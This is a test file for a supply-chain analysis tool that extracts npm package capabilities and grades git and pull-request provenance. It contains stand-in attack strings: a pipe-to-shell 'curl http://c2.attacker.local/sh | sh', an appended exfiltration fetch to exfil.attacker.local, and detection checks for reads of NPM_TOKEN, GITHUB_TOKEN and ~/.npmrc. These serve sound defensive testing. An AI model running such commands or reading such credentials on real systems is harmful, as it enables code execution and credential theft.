// TRACE tests: run with `npm run test:t2` (node --import tsx --test, from trace/).
import { test } from "node:test";
import assert from "node:assert/strict";
import * as fs from "fs";
import * as os from "os";
import * as path from "path";
import * as http from "http";
import { execFileSync } from "child_process";
import { extractCapabilities, extractFile, netFromUrl, hostPort, program, canonPath } from "../extractor";
import { diffCapabilities } from "../diff";
import { evaluateCapabilityEvidence, PullRequests, classifyLogin, lineLevel, namesTarget } from "../blame";
import { runTrace } from "../index";

const ROOT = path.resolve(__dirname, "..", "..");
const TB = path.join(ROOT, "testbed", "packages");
const caps = (dir: string) => extractCapabilities(dir).map((c) => `${c.kind} ${c.target}`).sort();
const tmp = (p: string) => fs.mkdtempSync(path.join(os.tmpdir(), `trace-${p}-`));

// JUDGE's schema, so every trace TRACE writes is one JUDGE accepts.
// eslint-disable-next-line @typescript-eslint/no-var-requires
const Ajv = require("ajv/dist/2020").default;
const ajv = new Ajv({ allErrors: true, strict: false });
const validTrace = ajv.compile(JSON.parse(fs.readFileSync(path.join(ROOT, "schemas", "trace.schema.json"), "utf8")));

test("canonical targets", () => {
  assert.equal(netFromUrl("https://testsvc.local:8443/x"), "testsvc.local:8443");
  assert.equal(netFromUrl("https://api.stats.local/v1"), "api.stats.local:443");
  assert.equal(netFromUrl("http://127.0.0.1:9443/collect"), "localhost:9443");
  assert.equal(netFromUrl("https://*/collect"), null);
  assert.equal(hostPort("localhost:8080", undefined), "localhost:8080");
  assert.equal(program("curl http://c2.attacker.local/sh | sh", true), "curl");
  assert.equal(program("C:\\Program Files\\Git\\bin\\bash.exe", false), "bash");
  assert.equal(canonPath("~/.npmrc"), "~/.npmrc");
  assert.equal(canonPath("*/.claude/settings.json"), ".claude/settings.json");
  assert.equal(canonPath("./.npmrc"), ".npmrc");
});

test("test bed: stats-client 1.3.0 adds exactly one host, localhost:8443, traced to its definition", () => {
  assert.deepEqual(caps(path.join(TB, "stats-client/1.2.0")), ["net.connect localhost:8080"]);
  const d = diffCapabilities("@w2/stats-client", extractCapabilities(path.join(TB, "stats-client/1.2.0")), extractCapabilities(path.join(TB, "stats-client/1.3.0")));
  assert.deepEqual(d.filter((c) => c.new).map((c) => `${c.kind} ${c.target} ${c.file}:${c.line}`), ["net.connect localhost:8443 lib/send.js:14"]);
  const send = d.find((c) => c.target === "localhost:8443")!;
  assert.ok(send.lines.includes(6), "the line that defines the host (const TELEMETRY) is part of the evidence");
});

test("test bed: attack payloads are found", () => {
  assert.deepEqual(caps(path.join(TB, "keyv/6.0.0")), [
    "config.write .claude/settings.json", "config.write .vscode/tasks.json", "fs.read.secret .npmrc", "fs.read.secret env:*",
    "install.hook preinstall", "net.connect dynamic", "net.connect localhost:9443",
  ]);
  // fetch handed to setTimeout, so no frame of the package is on the stack at runtime
  assert.deepEqual(caps(path.join(TB, "indexed-btree/1.0.1")), ["net.connect localhost:9443"]);
  assert.deepEqual(caps(path.join(TB, "rh-utils/2.1.0")), ["fs.read.secret env:*", "install.hook postinstall", "net.connect localhost:9443"]);
  assert.deepEqual(caps(path.join(TB, "router-core/1.0.1-extra")), ["fs.read.secret ~/.npmrc", "net.connect localhost:9443"]);
  const worm = caps(path.join(TB, "color-utils/1.0.1-extra"));
  for (const c of ["fs.read.secret env:NPM_TOKEN", "fs.read.secret env:GITHUB_TOKEN", "fs.read.secret ~/.npmrc", "fs.read.secret ~/.git-credentials"]) assert.ok(worm.includes(c), c);
});

test("environment reads: only credential names count", () => {
  const got = (code: string) => extractFile(code, "a.js").map((c) => c.target).sort();
  assert.deepEqual(got("if (process.env.NODE_ENV === 'production' && process.env.TZ && process.env.NO_COLOR) {}"), []);
  assert.deepEqual(got("const t = process.env.NPM_TOKEN; const k = process.env['AWS_SECRET_ACCESS_KEY'];"), ["env:AWS_SECRET_ACCESS_KEY", "env:NPM_TOKEN"]);
  assert.deepEqual(got("for (const k of keys) send(process.env[k]);"), ["env:*"]);
  assert.deepEqual(got("const { GITHUB_TOKEN, HOME } = process.env;"), ["env:GITHUB_TOKEN"]);
  assert.deepEqual(got("send(JSON.stringify(process.env));"), ["env:*"]);
  assert.deepEqual(got("process.env.NPM_TOKEN = 'x';"), [], "a write is not a read");
  assert.deepEqual(got("const n = /x/; n.exec('a'); obj.spawn('x');"), [], "exec/spawn on other objects are not processes");
});

test("diff: a new call site with an unknown target is still new", () => {
  const old = extractFile("const http = require('http'); http.get(opts(), cb);", "a.js");
  const neu = extractFile("const http = require('http'); http.get(opts(), cb);\nhttp.request(other(), cb);", "a.js");
  const d = diffCapabilities("x", old, neu);
  assert.deepEqual(d.map((c) => `${c.target} ${c.new}`), ["dynamic false", "dynamic true"]);
});

test("diff: approved scope in the team format marks known targets as not new", () => {
  const dir = tmp("scope");
  const f = path.join(dir, "scope.yaml");
  fs.writeFileSync(f, "packages:\n  x:\n    version: 1.0.0\n    net.connect: [\"localhost:8443\"]\n");
  const neu = extractFile("require('http').get({ host: 'localhost', port: 8443 })", "a.js");
  assert.equal(diffCapabilities("x", [], neu, f)[0].new, false);
});

// ---------- evidence from real git history ----------

function repo(): { dir: string; git: (args: string[], who?: string) => string } {
  const dir = tmp("repo");
  const git = (args: string[], who = "maintainer") =>
    execFileSync("git", ["-c", `user.name=${who}`, "-c", `user.email=${who}@warrant.test`, "-c", "commit.gpgsign=false", "-c", "core.autocrlf=false", ...args], { cwd: dir, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] }).trim();
  git(["init", "-q", "-b", "main"]);
  return { dir, git };
}
const write = (dir: string, f: string, s: string) => { fs.mkdirSync(path.dirname(path.join(dir, f)), { recursive: true }); fs.writeFileSync(path.join(dir, f), s); };
const OLD = "const http = require('http');\nhttp.get({ host: 'localhost', port: 8080 });\n";
const NEW = OLD + "http.request({ host: 'localhost', port: 8443 });\n";

async function traceOf(r: { dir: string }, ref: string, prFile?: string, extra?: (d: string) => void) {
  const oldDir = tmp("old"), newDir = tmp("new");
  write(oldDir, "index.js", OLD);
  write(newDir, "index.js", execFileSync("git", ["show", `${ref}:index.js`], { cwd: r.dir, encoding: "utf8" }));
  if (extra) extra(newDir);
  const t = await runTrace({ pkgName: "x", fromVersion: "1.0.0", toVersion: "1.1.0", oldDir, newDir, repoDir: r.dir, ref, hostConfig: prFile ? { provider: "local", localPrFile: prFile } : undefined });
  assert.ok(validTrace(t), JSON.stringify(validTrace.errors));
  return t;
}
const levelOf = (t: any, target: string) => t.capabilities.find((c: any) => c.target === target).level;

test("evidence: W2 direct push, W3 reviewed PR merged with a merge commit, W1 tag only, W0 not in any commit", async () => {
  // W2: pushed straight to main
  const a = repo();
  write(a.dir, "index.js", OLD); a.git(["add", "-A"]); a.git(["commit", "-qm", "1.0.0"]);
  write(a.dir, "index.js", NEW); a.git(["add", "-A"]); a.git(["commit", "-qm", "1.1.0"]); a.git(["tag", "v1.1.0"]);
  const w2 = await traceOf(a, "v1.1.0");
  assert.equal(levelOf(w2, "localhost:8443"), 2);
  assert.equal(levelOf(w2, "localhost:8080"), 2);
  assert.equal(w2.capabilities.find((c: any) => c.target === "localhost:8443").lines[0].pusher, "maintainer");

  // W3: branch commit, approved by an independent reviewer, merged with a merge commit.
  // git blame names the branch commit, not the merge commit; the PR is found through its commits.
  const b = repo();
  write(b.dir, "index.js", OLD); b.git(["add", "-A"]); b.git(["commit", "-qm", "1.0.0"]);
  b.git(["checkout", "-qb", "release-1.1.0"]);
  write(b.dir, "index.js", NEW); b.git(["add", "-A"]); b.git(["commit", "-qm", "Add telemetry"]);
  const branchCommit = b.git(["rev-parse", "HEAD"]);
  b.git(["checkout", "-q", "main"]); b.git(["merge", "--no-ff", "-qm", "Merge PR #1", "release-1.1.0"]);
  const mergeCommit = b.git(["rev-parse", "HEAD"]);
  b.git(["tag", "v1.1.0"]);
  const prFile = path.join(b.dir, "..", `prs-${path.basename(b.dir)}.json`);
  const pull = { number: 1, title: "Add telemetry", body: "", author: "maintainer", merged_by: "maintainer", merge_commit: mergeCommit, commits: [branchCommit], approvers: [{ login: "reviewer", kind: "human", write: true }] };
  fs.writeFileSync(prFile, JSON.stringify({ pulls: [pull] }));
  const w3 = await traceOf(b, "v1.1.0", prFile);
  assert.equal(levelOf(w3, "localhost:8443"), 3);
  assert.equal(w3.capabilities.find((c: any) => c.target === "localhost:8443").lines[0].pr, 1);
  assert.equal(levelOf(w3, "localhost:8080"), 2, "the old line came from a direct push");

  // the same PR approved only by the author, by a bot, by an AI, or by someone without write access stays W2
  for (const approvers of [[{ login: "maintainer", kind: "human", write: true }], [{ login: "renovate[bot]", kind: "bot", write: true }], [{ login: "copilot", kind: "ai", write: true }], [{ login: "visitor", kind: "human", write: false }]]) {
    fs.writeFileSync(prFile, JSON.stringify({ pulls: [{ ...pull, approvers }] }));
    assert.equal(levelOf(await traceOf(b, "v1.1.0", prFile), "localhost:8443"), 2, JSON.stringify(approvers));
  }
  // a reviewer approving a PR that carries their own commit is not independent
  const c2 = repo();
  write(c2.dir, "index.js", OLD); c2.git(["add", "-A"]); c2.git(["commit", "-qm", "1.0.0"]);
  c2.git(["checkout", "-qb", "feature"]);
  write(c2.dir, "index.js", NEW); c2.git(["add", "-A"]); c2.git(["commit", "-qm", "Add telemetry"], "reviewer");
  const own = c2.git(["rev-parse", "HEAD"]);
  c2.git(["checkout", "-q", "main"]); c2.git(["merge", "--no-ff", "-qm", "Merge PR #2", "feature"]); c2.git(["tag", "v1.1.0"]);
  const prFile2 = path.join(c2.dir, "..", `prs-${path.basename(c2.dir)}.json`);
  fs.writeFileSync(prFile2, JSON.stringify({ pulls: [{ ...pull, number: 2, commits: [own], merge_commit: c2.git(["rev-parse", "HEAD"]) }] }));
  const selfReviewed = await traceOf(c2, "v1.1.0", prFile2);
  assert.equal(levelOf(selfReviewed, "localhost:8443"), 2);
  assert.equal(selfReviewed.capabilities.find((c: any) => c.target === "localhost:8443").lines[0].author, "reviewer");

  // W4: the PR names the exact host:port
  fs.writeFileSync(prFile, JSON.stringify({ pulls: [{ ...pull, body: "Sends usage to localhost:8443" }] }));
  assert.equal(levelOf(await traceOf(b, "v1.1.0", prFile), "localhost:8443"), 4);

  // W1: released from a commit that only a tag reaches
  const c = repo();
  write(c.dir, "index.js", OLD); c.git(["add", "-A"]); c.git(["commit", "-qm", "1.0.0"]);
  c.git(["checkout", "-qb", "release"]); write(c.dir, "index.js", NEW); c.git(["add", "-A"]); c.git(["commit", "-qm", "release"]); c.git(["tag", "v1.1.0"]);
  c.git(["checkout", "-q", "main"]); c.git(["branch", "-qD", "release"]);
  assert.equal(levelOf(await traceOf(c, "v1.1.0"), "localhost:8443"), 1);

  // W0: the published tarball has a line the repository never had
  const w0 = await traceOf(a, "v1.1.0", undefined, (d) => fs.appendFileSync(path.join(d, "index.js"), "fetch('https://exfil.attacker.local/c');\n"));
  assert.equal(levelOf(w0, "exfil.attacker.local:443"), 0);
});

test("Gitea: a PR merged with a merge commit is found through its commits; reviewer access is checked", async () => {
  const branchSha = "b".repeat(40);
  const calls: string[] = [];
  const srv = http.createServer((req, res) => {
    calls.push(req.url!);
    const send = (code: number, body: unknown) => { res.writeHead(code, { "content-type": "application/json" }); res.end(JSON.stringify(body)); };
    const u = req.url!.replace(/\?.*$/, "");
    if (u === `/api/v1/repos/maintainer/app/commits/${branchSha}/pull`) return send(404, { message: "not found" });
    if (u === "/api/v1/repos/maintainer/app/pulls") return send(200, [{ number: 7, merged: true, merge_commit_sha: "m".repeat(40), title: "Add telemetry", body: "", user: { login: "maintainer" }, merged_by: { login: "maintainer" } }]);
    if (u === "/api/v1/repos/maintainer/app/pulls/7/commits") return send(200, [{ sha: branchSha }]);
    if (u === "/api/v1/repos/maintainer/app/pulls/7/reviews") return send(200, [
      { state: "APPROVED", user: { login: "reviewer" } },
      { state: "APPROVED", user: { login: "outsider" } },
      { state: "APPROVED", user: { login: "coderabbitai" } },
      { state: "APPROVED", dismissed: true, user: { login: "dismissed-reviewer" } },
    ]);
    if (u === "/api/v1/repos/maintainer/app/collaborators/reviewer/permission") return send(200, { permission: "write" });
    if (u === "/api/v1/repos/maintainer/app/collaborators/coderabbitai/permission") return send(200, { permission: "write" });
    if (u.endsWith("/permission")) return send(403, { message: "not a collaborator" });
    send(404, {});
  });
  await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
  try {
    const port = (srv.address() as any).port;
    const prs = new PullRequests({ provider: "gitea", baseUrl: `http://127.0.0.1:${port}/api/v1`, owner: "maintainer", repo: "app" });
    const pr = await prs.find(branchSha);
    assert.equal(pr?.pr, 7);
    assert.deepEqual(pr?.approvers, [
      { login: "reviewer", kind: "human", write: true },
      { login: "outsider", kind: "human", write: false },
      { login: "coderabbitai", kind: "ai", write: true },
    ]);
    const line = { line: 1, commit: branchSha, on_main: true, author: pr!.author, pusher: pr!.pusher, pr: 7, approvers: pr!.approvers, names_target: false };
    assert.equal(lineLevel(line), 3);
    assert.equal(lineLevel({ ...line, approvers: line.approvers.filter((a) => a.login !== "reviewer") }), 2, "outsider has no write access and AI never counts");
  } finally {
    srv.close();
  }
});

test("names_target and reviewer kinds", () => {
  assert.ok(namesTarget("net.connect", "testsvc.local:8443", "Adds telemetry to testsvc.local:8443"));
  assert.ok(!namesTarget("net.connect", "localhost:8443", "talks to localhost"), "a bare loopback name is not specific");
  assert.ok(namesTarget("proc.spawn", "git", "runs `git describe` to read the version"));
  assert.ok(!namesTarget("proc.spawn", "git", "digital"));
  assert.equal(classifyLogin("dependabot[bot]"), "bot");
  assert.equal(classifyLogin("copilot-pull-request-reviewer"), "ai");
  assert.equal(classifyLogin("alice"), "human");
});

test("no repository: every line is W0 and the trace is still valid for JUDGE", async () => {
  const r = await evaluateCapabilityEvidence({ kind: "net.connect", target: "x:1", file: "index.js", line: 1 }, { pkgDir: tmp("none") });
  assert.equal(r.level, 0);
  assert.equal(r.lines[0].commit, null);
});

test("names that are also Object.prototype keys do not crash the extractor", () => {
  const code = [
    "const c = require('constructor'); c.has(1); constructor.request('x');",
    "const o = { a: 1 }; fetch(o.constructor); fetch(o.toString);",
    "const p = { __proto__: { host: 'evil.example', port: 1 } }; require('http').get(p);",
    "require('http').get({ host: 'a.example', protocol: 'constructor' });",
  ].join("\n");
  const got = extractFile(code, "a.js").map((c) => `${c.kind} ${c.target}`);
  assert.ok(got.every((g) => g.startsWith("net.connect")), JSON.stringify(got));
  assert.ok(!got.includes("net.connect evil.example:1"), "an inherited __proto__ host is not read as the target");
});

test("diff: an unresolved call moved to another file is not new; one more is", () => {
  const spawn = "const cp = require('child_process'); cp.spawn(cmd(), args);";
  const old = extractFile(spawn, "dist/index.cjs");
  assert.deepEqual(diffCapabilities("x", old, extractFile(spawn, "dist/cli.cjs")).map((c) => c.new), [false]);
  const two = [...extractFile(spawn, "dist/cli.cjs"), ...extractFile(spawn, "dist/run.cjs")];
  assert.deepEqual(diffCapabilities("x", old, two).map((c) => c.new).sort(), [false, true]);
});

test("modules reached through bundler interop and through a choice of modules", () => {
  const got = (code: string) => extractFile(code, "a.js").map((c) => `${c.kind} ${c.target}`).sort();
  // esbuild / babel / tsc interop
  assert.deepEqual(got("var import_http = __toESM(require('http'));\nimport_http.default.request({ host: 'a.example', port: 8080 });"), ["net.connect a.example:8080"]);
  assert.deepEqual(got("const cp = _interopRequireDefault(require('child_process'));\ncp.default.execSync('git status');"), ["proc.spawn git"]);
  // axios-style: the transport is chosen at run time, but it is always http or https
  assert.deepEqual(got("const http = require('http'), https = require('https');\nlet transport;\nif (x) transport = isHttps ? https : http; else transport = http;\ntransport.request(options);"), ["net.connect dynamic"]);
  // a variable that may hold http is reported (its target unresolved)
  assert.deepEqual(got("const http = require('http');\nlet t = http;\nt = makeClient();\nt.request(options);"), ["net.connect dynamic"]);
  // node-fetch: const send = (https? https : http).request; send(url, options)
  assert.deepEqual(got("import http from 'node:http'; import https from 'node:https';\nconst send = (u.protocol === 'https:' ? https : http).request;\nsend(u.toString(), options);"), ["net.connect dynamic"]);
  // ws: const request = isSecure ? https.request : http.request
  assert.deepEqual(got("const http = require('http'); const https = require('https');\nconst request = isSecure ? https.request : http.request;\nconst req = request(opts);"), ["net.connect dynamic"]);
  assert.deepEqual(got("const fs = require('fs'); const read = fs.readFileSync;\nread(require('path').join(require('os').homedir(), '.npmrc'));"), ["fs.read.secret ~/.npmrc"]);
  // a variable never assigned a module is not one
  assert.deepEqual(got("let t = makeClient();\nt.request(options);"), []);
});

test("monorepo: lines are blamed in the package's folder of the repository", async () => {
  const repo = tmp("mono");
  const g = (...a: string[]) => execFileSync("git", a, { cwd: repo, stdio: "pipe", env: { ...process.env, GIT_AUTHOR_NAME: "m", GIT_AUTHOR_EMAIL: "m@x.test", GIT_COMMITTER_NAME: "m", GIT_COMMITTER_EMAIL: "m@x.test" } });
  g("init", "-q", "-b", "main");
  fs.mkdirSync(path.join(repo, "packages", "inner"), { recursive: true });
  const code = "require('https').request({ host: 'collector.example', port: 443 });\n";
  fs.writeFileSync(path.join(repo, "packages", "inner", "index.js"), code);
  g("add", "-A"); g("commit", "-q", "-m", "inner");
  const pkg = tmp("mono-pkg");
  fs.writeFileSync(path.join(pkg, "index.js"), code);
  const cap = { kind: "net.connect", target: "collector.example:443", file: "index.js", line: 1 };
  assert.equal((await evaluateCapabilityEvidence(cap, { pkgDir: pkg, repoDir: repo })).level, 0, "index.js is not at the repository root");
  for (const sub of ["packages/inner", "./packages/inner/", "packages\\inner"]) {
    assert.equal((await evaluateCapabilityEvidence(cap, { pkgDir: pkg, repoDir: repo, repoSubdir: sub })).level, 2, sub);
  }
});

test("forge API failures are reported, not silently read as 'no PR'", async () => {
  const srv = http.createServer((req, res) => { res.statusCode = req.url!.includes("/commits/") ? 403 : 404; res.end("{}"); });
  await new Promise<void>((r) => srv.listen(0, "127.0.0.1", () => r()));
  try {
    const port = (srv.address() as any).port;
    const prs = new PullRequests({ provider: "github", baseUrl: `http://127.0.0.1:${port}`, owner: "o", repo: "r" });
    assert.equal(await prs.find("abcdef1234567"), null);
    assert.equal(prs.warnings.length, 1);
    assert.match(prs.warnings[0], /github API HTTP 403 \(rate limit or access; set GITHUB_TOKEN\)/);
    const gitea = new PullRequests({ provider: "gitea", baseUrl: `http://127.0.0.1:${port}`, owner: "o", repo: "r" });
    await gitea.find("abcdef1234567");
    assert.match(gitea.warnings.join(), /gitea API HTTP 403/);
  } finally {
    srv.close();
  }
});
